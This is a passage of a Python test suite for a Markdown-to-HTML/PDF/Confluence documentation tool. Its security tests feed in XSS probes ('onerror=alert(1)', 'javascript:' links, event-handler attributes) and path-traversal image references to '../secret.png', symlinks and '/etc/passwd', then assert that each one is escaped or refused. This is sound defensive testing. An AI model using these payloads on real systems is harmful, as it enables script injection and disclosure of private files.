            out = doc_kit.page.build_markdown_file(src, kit_css=kit)

        class Collect(html.parser.HTMLParser):
            def __init__(self):
                super().__init__(convert_charrefs=True)
                self.events, self.tags, self.in_island, self.island = [], [], False, ""

            def handle_starttag(self, tag, attrs):
                self.tags.append(tag)
                self.events += [(tag, k) for k, _ in attrs if k.lower().startswith("on")]
                self.in_island = tag == "script" and ("id", "dk-data") in attrs

            def handle_endtag(self, tag):
                self.in_island = False

            def handle_data(self, data):
                if self.in_island:
                    self.island += data

        c = Collect()
        c.feed(out)
        self.assertEqual(c.events, [], "no event-handler attribute reaches the page")
        self.assertEqual(c.tags.count("script"), 2, "only the data island and the page script are scripts")
        self.assertIn("<figcaption>&lt;img src=x onerror=alert(1)&gt;</figcaption>", out, "(a) alt is escaped in the caption")
        self.assertIn("&lt;div onclick=", out, "(c) unsafe raw HTML is shown as text")
        self.assertIn('<div class="ok">Safe <b>raw</b> HTML stays markup.</div>', out, "safe raw HTML still passes")
        self.assertIn("<kbd>K</kbd>", out)
        self.assertIn("&lt;span onmouseover=", out, "(c) unsafe inline HTML is shown as text")
        self.assertIn('<img src="data:image/svg+xml;base64,', out, "an SVG that can run script is embedded as an image")
        self.assertIn('<figure class="dk-fig" role="img" aria-label="clean"><svg', out, "a clean SVG is still inlined")
        self.assertNotIn("<", c.island, "(d) the JSON data island holds no '<' at all")
        payload = json.loads(c.island)
        self.assertIn("<!-- <script>", payload["glossary"][0]["desc"])
        self.assertEqual(doc_kit.check.check_page_html(out, expected_kit=kit), [], "the built page passes dockit check")

    def test_local_images_are_confined_to_the_source_tree(self):
        png = b"\x89PNG\r\n\x1a\n" + b"\x00\x00\x00\rIHDR" + b"\x00" * 17
        with tempfile.TemporaryDirectory() as td:
            root = pathlib.Path(td)
            doc = root / "doc"
            (doc / "img").mkdir(parents=True)
            (doc / "img" / "ok.png").write_bytes(png)
            (doc / "img" / "logo.svg").write_text('<?xml version="1.0"?>\n<svg xmlns="http://www.w3.org/2000/svg"></svg>')
            (root / "secret.png").write_bytes(png + b"OUTSIDE-SECRET")
            (doc / "fake.png").write_text("password=OUTSIDE-SECRET")
            (doc / "notes.txt").write_text("OUTSIDE-SECRET")
            (doc / "big.png").write_bytes(png + b"\x00" * (6 * 1024 * 1024))
            (doc / "link.png").symlink_to(root / "secret.png")
            (doc / "page.md").write_text(
                "# Images\n\n"
                "![ok](img/ok.png)\n\n"
                "![logo](img/logo.svg)\n\n"
                f"![abs]({root / 'secret.png'})\n\n"
                "![up](../secret.png)\n\n"
                "![sneaky](img/../../secret.png)\n\n"
                "![link](link.png)\n\n"
                "![fake](fake.png)\n\n"
                "![notes](notes.txt)\n\n"
                "![big](big.png)\n\n"
                "Inline ![iabs](/etc/passwd) and ![ilink](link.png).\n",
                encoding="utf-8",
            )
            r = run_cli("html", str(doc / "page.md"), "-o", str(root / "out.html"))
            out = (root / "out.html").read_text(encoding="utf-8") if r.returncode == 0 else ""
        self.assertEqual(r.returncode, 0, r.stderr + r.stdout)
        import base64

        self.assertIn('<img src="data:image/png;base64,' + base64.b64encode(png).decode() + '" alt="ok">', out)
        self.assertIn('<figure class="dk-fig" role="img" aria-label="logo"><svg', out, "an SVG in the tree is still inlined")
        self.assertFalse(base64.b64encode(b"OUTSIDE-SECRET").decode()[:12] in out, "no outside bytes are embedded")
        self.assertFalse("OUTSIDE-SECRET" in out, "no outside text is embedded")
        self.assertEqual(out.count("data:image/"), 1, "only the one real image in the tree is embedded")
        for alt in ("abs", "up", "sneaky", "link", "fake", "notes", "big"):
            self.assertIn(f"<p>{alt}</p>", out, f"a refused block image keeps its alt text: {alt}")
        self.assertIn("Inline iabs and ilink.", out)
        self.assertFalse("secret.png" in out, "a refused path is not echoed into the page")
        self.assertFalse("/etc/passwd" in out, "a refused path is not echoed into the page")
        for alt_path in ("secret.png", "link.png", "fake.png", "notes.txt", "big.png", "/etc/passwd"):
            self.assertIn(alt_path, r.stderr, f"a refused image is named on stderr: {alt_path}")
        self.assertIn("warning", r.stderr)

    def test_text_is_escaped_exactly_once_on_every_path_and_entity_references_pass_through_issue_61(self):
        md = (
            "# Q&A <Guide> &amp; more\n\n"
            "## R&D plans\n\nAT&amp;T &copy; and a bare & here.\n\n"
            '## Two\n\n[R&D]{tip="A & B <c>"} [q](https://example.com/s?a=1&b=2)\n'
        )
        with tempfile.TemporaryDirectory() as td:
            src = pathlib.Path(td) / "esc.md"
            src.write_text(md, encoding="utf-8")
            out = doc_kit.page.build_markdown_file(src, kit_css=BUILT_CSS.read_text(encoding="utf-8").strip())
        self.assertNotIn("&amp;amp;", out)
        self.assertNotIn("&amp;lt;", out)
        self.assertNotIn("&amp;copy;", out)
        self.assertIn("<title>Q&amp;A &lt;Guide&gt; &amp; more</title>", out)
        self.assertIn('<a href="#r-d-plans">R&amp;D plans</a>', out, "the TOC entry")
        self.assertIn('aria-label="Link to R&amp;D plans"', out)
        self.assertIn("<p>AT&amp;T &copy; and a bare &amp; here.</p>", out)
        self.assertIn('href="https://example.com/s?a=1&amp;b=2"', out)
        data = json.loads(re.search(r'<script id="dk-data" type="application/json">(.*?)</script>', out).group(1))
        self.assertEqual(data["search"][0]["title"], "R&D plans")
        self.assertEqual(data["search"][0]["sub"], "AT&T © and a bare & here.")
        self.assertEqual(data["terms"]["tip-1"], {"title": "R&D", "desc": "A & B <c>", "href": ""})

    _CF_ESCAPED_TEXT = (
        "<h2>a &lt;b&gt; c</h2>"
        '<p>&lt;div onclick="alert(1)"&gt;x&lt;/div&gt;</p>'
        '<p>&lt;span class="x"&gt;y&lt;/span&gt; and &amp;lt;b&amp;gt; and AT&amp;amp;T and R&amp;D</p>'
        '<ac:structured-macro ac:name="info"><ac:rich-text-body>'
        '<ac:structured-macro ac:name="code"><ac:plain-text-body><![CDATA[if (a &amp;&amp; b) { x <y> }]]></ac:plain-text-body></ac:structured-macro>'
        "<p>inside &lt;em&gt;</p></ac:rich-text-body></ac:structured-macro>"
        "<pre>&lt;tag&gt; &amp;amp;</pre><p>Use <code>&lt;x&gt; &amp;amp;</code> here.</p>"
    )

    def test_confluence_import_never_turns_escaped_text_into_markup_through_import_and_the_next_build_issue_64(self):
        md = doc_kit.confluence.confluence_to_markdown(self._CF_ESCAPED_TEXT)
        self.assertFalse(re.search(r"(?m)^\s*<(?!tag> )", md), "only the <pre> code line starts with '<'")
        self.assertNotIn("<span", md)
        self.assertNotIn("<div", md)
        self.assertIn("## a &lt;b> c", md)
        self.assertIn("&lt;div onclick=", md)
        self.assertIn("AT&amp;amp;T and R&D", md, "a reference in the text stays a reference, a bare & stays bare")
        self.assertIn("```\nif (a &amp;&amp; b) { x <y> }\n```", md, "CDATA code is kept verbatim, even inside a macro")
        self.assertIn("```\n<tag> &amp;\n```", md, "<pre> text is decoded once")
        self.assertIn("`<x> &amp;`", md, "inline code is decoded once")
        self.assertIn("inside &lt;em>", md)
        page = doc_kit.markdown.MarkdownCompiler(REPO).compile(md)[1]
        self.assertNotIn('<span class="x">', page)
        self.assertIn("&lt;div onclick=", page)
        self.assertIn("AT&amp;amp;T and R&amp;D", page)
        self.assertIn(">a &lt;b&gt; c<", page)

    def test_directive_inside_a_code_fence_is_code_and_unknown_unclosed_or_stray_directives_warn_issue_66(self):
        md = (
            ":::note Close\n```md\n:::\n```\nafter the fence\n:::\n\n"
            ":::warnning Typo\nbody\n:::\n\n"
            "para\n:::\npara\n\n"
            ":::deep Never closed\n## Hidden\n"
        )
        comp = doc_kit.markdown.MarkdownCompiler(REPO)
        body = comp.compile(md)[1]
        self.assertIn("<pre><code>:::</code></pre></div>\n<p>after the fence</p></div>", body)
        self.assertEqual(
            comp.warnings,
            [
                doc_kit.markdown.CompileWarning(
                    8, "unknown directive :::warnning: its title is dropped and its body is shown as plain blocks"
                ),
                doc_kit.markdown.CompileWarning(13, "a ':::' line closes no directive: it is shown as text"),
                doc_kit.markdown.CompileWarning(16, ":::deep is never closed: it runs to the end of the document"),
            ],
        )
        cf = doc_kit.confluence.markdown_to_confluence(md)
        self.assertIn("<![CDATA[:::]]>", cf, "the Confluence export reads fences the same way")
        self.assertIn("<p>after the fence</p></ac:rich-text-body>", cf)

    def test_headings_lift_the_first_h1_avoid_page_ids_and_speak_the_page_language_issue_67(self):
        kit = BUILT_CSS.read_text(encoding="utf-8").strip()
        with tempfile.TemporaryDirectory() as td:
            src = pathlib.Path(td) / "h.md"
            src.write_text(":::tldr\n- a\n:::\n\n# Real Title\n\n## All\n\nx\n\n## dk-search\n\ny\n", encoding="utf-8")
            page = doc_kit.page.build_markdown_file(src, kit_css=kit)
            src.write_text("# 見出し\n\n## 設定する\n\n本文です。\n", encoding="utf-8")
            ja = doc_kit.page.build_markdown_file(src, kit_css=kit)
        self.assertEqual(page.count("<h1"), 1, "the first H1 becomes the page title, once")
        self.assertIn("<title>Real Title</title>", page)
        self.assertRegex(page, r'<header class="dk-header">.*<h1>Real Title</h1>')
        self.assertIn('<h2 id="all-2">', page)
        self.assertIn('<h2 id="dk-search-2">', page)
        self.assertEqual(doc_kit.check.check_page_html(page, expected_kit=kit), [])
        self.assertIn('aria-label="設定するへのリンク"', ja)
        dup = doc_kit.page.assemble_document(title="T", lang="en", body_html='<p id="x">a</p><p id="x">b</p>', kit_css=kit)
        self.assertEqual(doc_kit.check.check_page_html(dup, expected_kit=kit), ["duplicate id: x (line 17)"])

    def test_cli_errors_for_missing_or_non_utf8_input_or_missing_browser_are_one_line_messages_not_tracebacks_issue_76(self):
        with tempfile.TemporaryDirectory() as td:
            t = pathlib.Path(td)
            bad = t / "bad.md"
            bad.write_bytes(b"# Bad \xff bytes\n")
            (t / "bad.html").write_bytes(b"<p>\xff</p>")
            stale = t / "stale.pdf"
            stale.write_bytes(b"%PDF-old")
            fake = t / "fake-browser"
            fake.write_text("#!/bin/sh\nexit 0\n")
            fake.chmod(0o755)
            cases = [
                (("check", str(t / "nope.html")), {}, "nope.html"),
                (("check", str(t / "bad.html")), {}, "UTF-8"),
                (("html", str(bad), "-o", str(t / "o.html")), {}, "UTF-8"),
                (("check", str(bad)), {}, "UTF-8"),
                (("confluence", str(bad), "-o", str(t / "o.xml")), {}, "UTF-8"),
                (("html", str(t / "bad.html"), "-o", str(t / "w.html")), {}, "UTF-8"),
                (("pdf", str(SRC_SAMPLE), "-o", str(t / "x.pdf")), {"DOCKIT_BROWSER": str(t / "no-such-browser")}, "DOCKIT_BROWSER"),
                (("pdf", str(SRC_SAMPLE), "-o", str(stale)), {"DOCKIT_BROWSER": str(fake)}, "no PDF"),
            ]
            for args, env, needle in cases:
                self._assert_dockit_fails_with_one_line_error(args, env, needle)
            self.assertEqual(stale.read_bytes(), b"%PDF-old", "a failed run leaves the earlier PDF alone")

    def _assert_dockit_fails_with_one_line_error(self, args, env, needle):
        with self.subTest(args=args[0], needle=needle):
            r = subprocess.run(
                [sys.executable, str(DOCKIT_BIN), *args],
                cwd=str(REPO),
                capture_output=True,
                text=True,
                env={**os.environ, **env},
            )
            self.assertNotEqual(r.returncode, 0, r.stdout)
            self.assertNotIn("Traceback", r.stderr)
            self.assertEqual(len(r.stderr.strip().splitlines()), 1, r.stderr)
            self.assertTrue(r.stderr.startswith("dockit"), r.stderr)
            self.assertIn(needle, r.stderr)

    def test_minify_tokenizes_strings_first_so_comment_lookalikes_inside_strings_stay_issue_76(self):
        css = "a{content:\"/* not a comment */\"}/* real */b{d:'x /* y */'} /* c */ e{f:g}"
        self.assertEqual(doc_kit.css.minify_css(css), "a{content:\"/* not a comment */\"}b{d:'x /* y */'}e{f:g}")

    def test_built_pages_carry_an_offline_content_security_policy_and_dev_pages_may_reach_their_event_stream_issue_73(self):
        kit = BUILT_CSS.read_text(encoding="utf-8").strip()
        page = doc_kit.page.assemble_document(title="T", lang="en", body_html="<p>x</p>", kit_css=kit)
        csp = re.search(r'<meta http-equiv="Content-Security-Policy" content="([^"]+)">', page)
        self.assertIsNotNone(csp)
        self.assertLess(page.index("Content-Security-Policy"), page.index("<style"), "the policy comes before anything it governs")
        directives = dict(d.strip().split(" ", 1) for d in csp.group(1).split(";") if d.strip())
        self.assertEqual(directives["default-src"], "'none'")
        self.assertEqual(directives["img-src"], "data:")
        self.assertEqual(directives["base-uri"], "'none'")
        self.assertEqual(directives["form-action"], "'none'")
        self.assertNotIn("connect-src", directives)
        dev = doc_kit.page.assemble_document(title="T", lang="en", body_html="<p>x</p>", kit_css=kit, dev_reload=True)
        self.assertIn("connect-src 'self'", dev)
        self.assertEqual(doc_kit.check.check_page_html(page, expected_kit=kit), [])

    _RUNBOOK_MD = """---
badge: v1.0
lead: Quick runbook with flow and checklist.
---

# Release Runbook

:::flow Release Pipeline
Write Markdown -> Run doctor -> Publish HTML & PDF
:::

## Checklist

- [x] Verify tests pass
- [ ] Export Confluence page

:::warn Caution
Double-check staging before release.
:::

```sh
dockit html release.md
```
"""

    def test_flow_svg_and_interactive_checklist_rendering(self):
        with tempfile.TemporaryDirectory() as td:
            p = pathlib.Path(td)
            src = p / "rel.md"
            out_html = p / "rel.html"
            src.write_text(self._RUNBOOK_MD, encoding="utf-8")

            r_build = run_cli("html", str(src), "-o", str(out_html))
            self.assertEqual(r_build.returncode, 0, r_build.stderr)
            built = out_html.read_text(encoding="utf-8")
            self.assertIn('class="dk-flow"', built)
            self.assertIn("<svg ", built)
            self.assertIn("Write Markdown", built)
            self.assertIn("Publish HTML &amp; PDF", built)
            self.assertIn('class="dk-check-wrap"', built)
            self.assertIn('class="dk-checklist"', built)
            self.assertIn("1 / 2 done", built)
            self.assertIn('class="dk-callout dk-callout-warn"', built)
            self.assertIn("dockit html release.md", built)

    def test_check_cli_on_markdown_and_all_readability_rules(self):
        with tempfile.TemporaryDirectory() as td:
            p = pathlib.Path(td)
            src = p / "good.md"
            src.write_text(self._RUNBOOK_MD, encoding="utf-8")
            r_doc = run_cli("check", str(src))
            self.assertEqual(r_doc.returncode, 0, r_doc.stderr)
            self.assertIn("100/100 (A)", r_doc.stdout)

            r_missing = run_cli("check", str(p / "missing.md"))
            self.assertNotEqual(r_missing.returncode, 0)
            self.assertIn("file not found", r_missing.stderr)

        bad_score, bad_findings = doc_kit.doctor.diagnose_markdown(
            "# Bad\n\n#### Skipped\n\n" + ("Very long unformatted sentence without breaks. " * 25) + "\n\n![](img.png)\n"
        )
        self.assertLess(bad_score, 80, "penalties of several rules accumulate")
        self.assertGreaterEqual(len(bad_findings), 3, "several rules trigger together")

        long_lines = "\n".join(f"- Short bullet item number {i} with clear text." for i in range(30))
        score_s, f_s = doc_kit.doctor.diagnose_markdown(f"# Doc\n\n## Details\n\n{long_lines}\n")
        self.assertIn("summary", [cat for cat, _ in f_s], "over 900 weighted chars without a lead or :::tldr")
        self.assertLess(score_s, 100)
        _, f_s_ok = doc_kit.doctor.diagnose_markdown(f"---\nlead: Clear summary.\n---\n\n# Doc\n\n## Details\n\n{long_lines}\n")
        self.assertNotIn("summary", [cat for cat, _ in f_s_ok])

        _, f_h = doc_kit.doctor.diagnose_markdown("# Title\n\n### Skipped\n")
        self.assertEqual([cat for cat, _ in f_h], ["heading"], "h1 followed by h3 skips a level")
        _, f_ui = doc_kit.doctor.diagnose_markdown(
            "# Title\n\n:::picker Choose\n### Option A\nBody\n:::\n\n:::cards 2\n### Card A\nBody\n:::\n"
        )
        self.assertNotIn("heading", [cat for cat, _ in f_ui], "### inside :::picker / :::cards is not a skipped level")

        unstructured = "\n\n".join(f"Short paragraph {i} with plain prose text here." for i in range(55))
        _, f_sec = doc_kit.doctor.diagnose_markdown(f"---\nlead: Has lead.\n---\n\n# Title\n\n## LongSec\n\n{unstructured}\n\n## Next\n")
        self.assertIn(
            "section", [cat for cat, _ in f_sec], "over 1800 weighted chars before the next heading with no list, table or directive"
        )

        wall = "One sentence here. Two sentence here. Three sentence here. Four sentence here. Five sentence here."
        _, f_p = doc_kit.doctor.diagnose_markdown(f"# Title\n\n{wall}\n")
        self.assertEqual([cat for cat, _ in f_p], ["paragraph"], "a paragraph of 5 sentences is a wall of text")

        _, f_img = doc_kit.doctor.diagnose_markdown("# Title\n\n![](img.png)\n")
        self.assertEqual([cat for cat, _ in f_img], ["a11y"], "an image needs alt text")
        _, f_img_ok = doc_kit.doctor.diagnose_markdown("# Title\n\n![Architecture diagram](img.png)\n")
        self.assertEqual(f_img_ok, [])

        _, f_acr = doc_kit.doctor.diagnose_markdown("# Title\n\nUse XYZQ first, XYZQ second, and XYZQ third.\n")
        self.assertEqual([cat for cat, _ in f_acr], ["glossary"], "an acronym used 3 times needs a definition")
        _, f_common = doc_kit.doctor.diagnose_markdown("# Title\n\nUse HTML first, HTML second, and HTML third.\n")
        self.assertEqual(f_common, [], "a common acronym needs no definition")
        _, f_defined = doc_kit.doctor.diagnose_markdown(
            "# Title\n\nUse XYZQ first, XYZQ second, and XYZQ third.\n\n:::glossary\n- XYZQ: Custom term.\n:::\n"
        )
        self.assertEqual(f_defined, [], "an acronym in :::glossary is defined")

        big_bullets = "\n".join(f"- Structured item {i:02d} describing a clear step in the workflow." for i in range(80))
        _, f_dep = doc_kit.doctor.diagnose_markdown(f"---\nlead: Long guide.\n---\n\n# Guide\n\n## Steps\n\n{big_bullets}\n")
        self.assertIn("depth", [cat for cat, _ in f_dep], "over 3600 weighted chars without :::deep")
        _, f_dep_ok = doc_kit.doctor.diagnose_markdown(
            f"---\nlead: Long guide.\n---\n\n# Guide\n\n## Steps\n\n{big_bullets}\n\n:::deep Spec\nDetail.\n:::\n"
        )
        self.assertNotIn("depth", [cat for cat, _ in f_dep_ok])

    def test_confluence_export_and_import_cli_roundtrip(self):
        with tempfile.TemporaryDirectory() as td:
            p = pathlib.Path(td)
            src = p / "rel.md"
            out_cf = p / "rel.xml"
            out_rt = p / "roundtrip.md"
            src.write_text(self._RUNBOOK_MD, encoding="utf-8")

            r_exp = run_cli("confluence", str(src), "-o", str(out_cf))
            self.assertEqual(r_exp.returncode, 0, r_exp.stderr)
            cf_xml = out_cf.read_text(encoding="utf-8")
            self.assertIn('ac:name="warning"', cf_xml)
            self.assertIn('ac:name="code"', cf_xml)
            self.assertIn('ac:name="panel"', cf_xml)
            self.assertIn("☑ Verify tests pass", cf_xml)
            self.assertIn("☐ Export Confluence page", cf_xml)

            r_imp = run_cli("confluence", str(out_cf), "-o", str(out_rt))
            self.assertEqual(r_imp.returncode, 0, r_imp.stderr)
            rt_md = out_rt.read_text(encoding="utf-8")
            self.assertIn(":::warn Caution", rt_md)
            self.assertIn("```sh", rt_md)
            self.assertIn("# Release Runbook", rt_md)

    def test_cli_build_neutralizes_javascript_url_in_page(self):
        with tempfile.TemporaryDirectory() as td:
            p = pathlib.Path(td)
            bad_md = p / "xss.md"
            bad_out = p / "xss.html"
            bad_md.write_text("# XSS Test\n\n[Click](javascript:alert(1))\n", encoding="utf-8")
            r = run_cli("html", str(bad_md), "-o", str(bad_out))
            self.assertEqual(r.returncode, 0, r.stderr)
            self.assertNotIn("javascript:", bad_out.read_text(encoding="utf-8"))

    def test_playground_bundle_substitutions_and_ui_hooks(self):
        with tempfile.TemporaryDirectory() as td:
            out_pg = pathlib.Path(td) / "playground.html"
            r_pg = run_cli("playground", "-o", str(out_pg))
            self.assertEqual(r_pg.returncode, 0, r_pg.stderr)
            pg_html = out_pg.read_text(encoding="utf-8")
            for placeholder in ("__KIT_CSS__", "__KIT_JS__", "__STUDIO_CSS__", "__STUDIO_JS__", "__STUDIO_TOKEN__"):
                self.assertNotIn(placeholder, pg_html)
            self.assertIn('<meta name="dk-studio-token" content="">', pg_html)
            for hook in (
                "dk-flow",
                "data-checklist",
                'id="btn-doctor"',
                'id="btn-undo"',
                'id="btn-redo"',
                'id="cmd-palette"',
                'id="slash-menu"',
                'id="side-handle"',
                'id="split-handle"',
                'id="find-bar"',
                'id="proj-search-in"',
                "data-preview-calm",
                'data-ins="tldr"',
                "pick_open_file",
                'sandbox="allow-scripts allow-modals"',
                'id="pv-bridge"',
                'referrerpolicy="no-referrer"',
            ):
                self.assertIn(hook, pg_html)
            pv_tag = re.search(r'<iframe id="pv"[^>]*>', pg_html).group(0)
            self.assertNotIn("allow-same-origin", pv_tag, "the preview has an opaque origin, never the app's origin, storage or bridge")
            studio_tpl = (REPO / "doc_kit" / "studio" / "index.html").read_text(encoding="utf-8")
            self.assertNotIn("style=", studio_tpl)

    def test_desktop_tauri_security_csp_and_bundle_assets(self):
        tauri_cfg = REPO / "desktop" / "src-tauri" / "tauri.conf.json"
        self.assertTrue(tauri_cfg.exists())
        cfg_text = tauri_cfg.read_text(encoding="utf-8")
        self.assertIn("doc-kit Studio", cfg_text)
        self.assertIn("default-src 'none'", cfg_text)
        self.assertIn("connect-src ipc: http://ipc.localhost", cfg_text)
        cfg_obj = json.loads(cfg_text)
        sec_cfg = cfg_obj["app"]["security"]
        self.assertEqual(sec_cfg.get("dangerousDisableAssetCspModification"), ["style-src"])
        csp_directives = {part.strip().split()[0]: part.strip().split()[1:] for part in sec_cfg["csp"].split(";") if part.strip()}
        self.assertEqual(csp_directives.get("frame-src"), ["'none'"])
        script_src = csp_directives.get("script-src", [])
        for forbidden in ("'unsafe-eval'", "http:", "https:", "*"):
            self.assertNotIn(forbidden, script_src)
        lib_rs = (REPO / "desktop" / "src-tauri" / "src" / "lib.rs").read_text(encoding="utf-8")
        self.assertIn(".on_navigation(", lib_rs)
        self.assertIn("is_allowed_webview_navigation(", lib_rs)
        info_plist = REPO / "desktop" / "src-tauri" / "Info.plist"
        self.assertTrue(info_plist.exists())
        self.assertIn("public.folder", info_plist.read_text(encoding="utf-8"))
        for ico in ("32x32.png", "128x128.png", "128x128@2x.png", "icon.ico", "icon.icns"):
            self.assertTrue((REPO / "desktop" / "src-tauri" / "icons" / ico).exists(), f"missing desktop icon {ico}")

    def test_slugger_and_frontmatter_units(self):
        sl = doc_kit.text.Slugger()
        self.assertEqual(sl.slug("日本語 見出し"), "日本語-見出し")
        self.assertEqual(sl.slug("<code>foo</code> &amp; Bar"), "foo-bar")
        self.assertEqual(sl.slug("!!!"), "section")
        self.assertEqual(sl.slug("Setup"), "setup")
        self.assertEqual(sl.slug("Setup"), "setup-2")
        self.assertEqual(sl.slug("Setup"), "setup-3")

        meta, body = doc_kit.text.parse_frontmatter(
            "\ufeff---\r\n"
            "# comment line\r\n"
            'title: "Quoted: Title"\r\n'
            "lead: 'Single quoted'\r\n"
            "url: https://example.com:8080/docs\r\n"
            "---\r\n"
            "# Body\r\n"
        )
        self.assertEqual(
            meta,
            {
                "title": "Quoted: Title",
                "lead": "Single quoted",
                "url": "https://example.com:8080/docs",
            },
        )
        self.assertEqual(body, "# Body\n")

        unclosed = "---\ntitle: Unclosed\n# Heading\n"
        self.assertEqual(doc_kit.text.parse_frontmatter(unclosed), ({}, unclosed))

    def test_build_wrap_flags_and_error_paths(self):
        with tempfile.TemporaryDirectory() as td:
            p = pathlib.Path(td)
            doc = p / "doc.md"
            doc.write_text("# Main\n\n## Sec 1\n\nText.\n\n## Sec 2\n\nMore.\n", encoding="utf-8")

            out_toc = p / "toc.html"
            r_toc = run_cli("html", str(doc), "-o", str(out_toc))
            self.assertEqual(r_toc.returncode, 0, r_toc.stderr)
            self.assertEqual(len(r_toc.stdout.strip().splitlines()), 1, "a build prints one line for the page")
            html_toc = out_toc.read_text(encoding="utf-8")
            self.assertIn('class="dk-toc"', html_toc)
            self.assertIn('class="dk-shell dk-shell-toc"', html_toc)

            notoc = p / "notoc.md"
            notoc.write_text("---\ntoc: false\n---\n" + doc.read_text(encoding="utf-8"), encoding="utf-8")
            out_notoc = p / "notoc.html"
            r_notoc = run_cli("html", str(notoc), "-o", str(out_notoc))
            self.assertEqual(r_notoc.returncode, 0, r_notoc.stderr)
            html_notoc = out_notoc.read_text(encoding="utf-8")
            self.assertNotIn('class="dk-toc"', html_notoc, "frontmatter `toc: false` omits the TOC")
            self.assertNotIn('class="dk-shell dk-shell-toc"', html_notoc)

            broken = p / "broken.md"
            broken.write_text("# Broken\n\nSee [missing](#no-such-anchor).\n", encoding="utf-8")
            r_fail = run_cli("html", str(broken), "-o", str(p / "b1.html"))
            self.assertEqual(r_fail.returncode, 1, "a broken internal link fails the page check")
            self.assertIn("broken internal link #no-such-anchor", r_fail.stderr)
            self.assertTrue((p / "b1.html").is_file(), "a page that fails the check is still written")

            r_missing = run_cli("html", str(p / "nope.md"))
            self.assertNotEqual(r_missing.returncode, 0)
            self.assertIn("file not found", r_missing.stderr)

            no_h1 = p / "noh1.html"
            no_h1.write_text("<p>No heading</p>", encoding="utf-8")
            r_noh1 = run_cli("html", str(no_h1), "-o", str(p / "noh1-out.html"))
            self.assertNotEqual(r_noh1.returncode, 0)
            self.assertIn("has no <h1>", r_noh1.stderr)

            styled = p / "styled.html"
            styled.write_text('<h1>Styled</h1><p style="color:red">hi</p>', encoding="utf-8")
            r_wfail = run_cli("html", str(styled), "-o", str(p / "w1.html"))
            self.assertEqual(r_wfail.returncode, 1)
            self.assertIn("inline style= forbidden", r_wfail.stderr)

    def test_minify_cli_valid_wcag_failure_and_missing_input(self):
        with tempfile.TemporaryDirectory() as td:
            p = pathlib.Path(td)
            good_css = p / "good.css"
            good_css.write_text(
                SRC_CSS.read_text(encoding="utf-8") + "\n/* comment */\nbody { color: var(--ink-primary); }\n", encoding="utf-8"
            )
            out_ok = p / "good.min.css"
            r_ok = run_cli("minify", str(good_css), "-o", str(out_ok))
            self.assertEqual(r_ok.returncode, 0, r_ok.stderr)
            self.assertEqual(out_ok.read_text(encoding="utf-8"), doc_kit.css.minify_css(good_css.read_text(encoding="utf-8")) + "\n")

            bad_css = p / "bad.css"
            bad_css.write_text(
                re.sub(r"--ink-primary: #[0-9a-f]{6}", "--ink-primary: #444444", SRC_CSS.read_text(encoding="utf-8"), count=1),
                encoding="utf-8",
            )
            partial_css = p / "partial.css"
            partial_css.write_text(":root { --bg-canvas: #111214; --ink-primary: #f5f5f5; }\n", encoding="utf-8")
            r_partial = run_cli("minify", str(partial_css), "-o", str(p / "partial.min.css"))
            self.assertEqual(r_partial.returncode, 1, "a stylesheet without the theme tokens is not a pass (#73)")
            self.assertIn("WCAG audit [dark]: --bg-surface is missing", r_partial.stderr)
            out_bad = p / "bad.min.css"
            r_bad = run_cli("minify", str(bad_css), "-o", str(out_bad))
            self.assertEqual(r_bad.returncode, 1)
            self.assertIn("WCAG AA contrast failure", r_bad.stderr)
            self.assertFalse(out_bad.exists(), "failed minify must not write output CSS")

            r_miss = run_cli("minify", str(p / "missing.css"), "-o", str(p / "m.css"))
            self.assertNotEqual(r_miss.returncode, 0)
            self.assertIn("source CSS not found", r_miss.stderr)

    def test_pdf_cli_html_input_and_error_paths(self):
        with tempfile.TemporaryDirectory() as td:
            p = pathlib.Path(td)
            html_in = p / "page.html"
            html_in.write_text("<!doctype html><html><body><h1>From HTML</h1></body></html>", encoding="utf-8")
            md_in = p / "doc.md"
            md_in.write_text("# From MD\n\nBody.\n", encoding="utf-8")
            log_file = p / "browser_args.json"
            stub_py = p / "stub_browser.py"
            stub_py.write_text(
                "import json, pathlib, sys\n"
                f"log = pathlib.Path({str(log_file)!r})\n"
                "log.write_text(json.dumps(sys.argv[1:]), encoding='utf-8')\n"
                "for a in sys.argv[1:]:\n"
                "    if a.startswith('--print-to-pdf='):\n"
                "        pathlib.Path(a.split('=', 1)[1]).write_bytes(b'%PDF-1.4\\n%%EOF\\n')\n",
                encoding="utf-8",
            )
            if os.name == "nt":
                stub_bin = p / "stub_browser.cmd"
                stub_bin.write_text(f'@echo off\r\n"{sys.executable}" "{stub_py}" %*\r\n', encoding="utf-8")
            else:
                stub_bin = p / "stub_browser"
                stub_bin.write_text(f'#!/bin/sh\nexec "{sys.executable}" "{stub_py}" "$@"\n', encoding="utf-8")
                stub_bin.chmod(0o755)

            env = dict(os.environ, DOCKIT_BROWSER=str(stub_bin))

            out_html_pdf = p / "from_html.pdf"
            r_html = subprocess.run(
                [sys.executable, str(DOCKIT_BIN), "pdf", str(html_in), "-o", str(out_html_pdf)],
                cwd=str(REPO),
                env=env,
                capture_output=True,
                text=True,
            )
            self.assertEqual(r_html.returncode, 0, r_html.stderr)
            self.assertTrue(out_html_pdf.read_bytes().startswith(b"%PDF-1.4"))
            seen_args = json.loads(log_file.read_text(encoding="utf-8"))
            self.assertEqual(seen_args[-1], html_in.resolve().as_uri(), "an .html input goes to the browser as its own file URI")

            out_md_pdf = p / "from_md.pdf"
            r_md = subprocess.run(
                [sys.executable, str(DOCKIT_BIN), "pdf", str(md_in), "-o", str(out_md_pdf)],
                cwd=str(REPO),
                env=env,
                capture_output=True,
                text=True,
            )
            self.assertEqual(r_md.returncode, 0, r_md.stderr)
            seen_md_args = json.loads(log_file.read_text(encoding="utf-8"))
            self.assertTrue(seen_md_args[-1].endswith("/print.html"), "Markdown is compiled to a temporary print.html first")

            r_miss = run_cli("pdf", str(p / "missing.html"))
            self.assertNotEqual(r_miss.returncode, 0)
            self.assertIn("file not found", r_miss.stderr)

            with (
                unittest.mock.patch.object(doc_kit.pdf, "_find_browser", return_value=None),
                self.assertRaises(SystemExit) as cm_nob,
            ):
                doc_kit.pdf.cmd_pdf(unittest.mock.Mock(input=str(html_in), out=str(p / "nob.pdf")))
            self.assertIn("no Chromium-family browser found", str(cm_nob.exception))

    def test_list_and_inline_escape_edge_cases(self):
        md = (
            "# Edges\n\n"
            "- outer\n"
            "  - mid\n"
            "    - leaf\n"
            "1. ordered one\n"
            "2. ordered two\n\n"
            "Use `<b>literal</b> *raw*` and A & B < C > D.\n\n"
            "~~~md\n"
            ":::info Not a directive\n"
            "inside tilde fence\n"
            ":::\n"
            "~~~\n"
        )
        comp = doc_kit.markdown.MarkdownCompiler(REPO)
